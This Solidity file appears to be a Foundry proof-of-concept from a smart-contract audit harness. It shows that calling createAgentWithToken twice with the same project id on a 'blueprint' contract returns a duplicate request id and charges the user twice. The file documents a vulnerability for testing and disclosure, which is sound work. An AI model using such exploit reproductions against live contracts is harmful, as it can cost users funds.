// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xBEEF);
        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("dup-project");
        string memory proposal = "proposal";
        string memory serverURL = "https://app.crestal.network";

        vm.startPrank(user);
        bytes32 req1 = blueprint.createAgentWithToken(pid, proposal, address(0), serverURL, address(mockToken));
        bytes32 req2 = blueprint.createAgentWithToken(pid, proposal, address(0), serverURL, address(mockToken));
        vm.stopPrank();

        assertEq(req1, req2, "duplicate request id");
        assertEq(mockToken.balanceOf(user), 800e18, "user paid twice");
    }
}
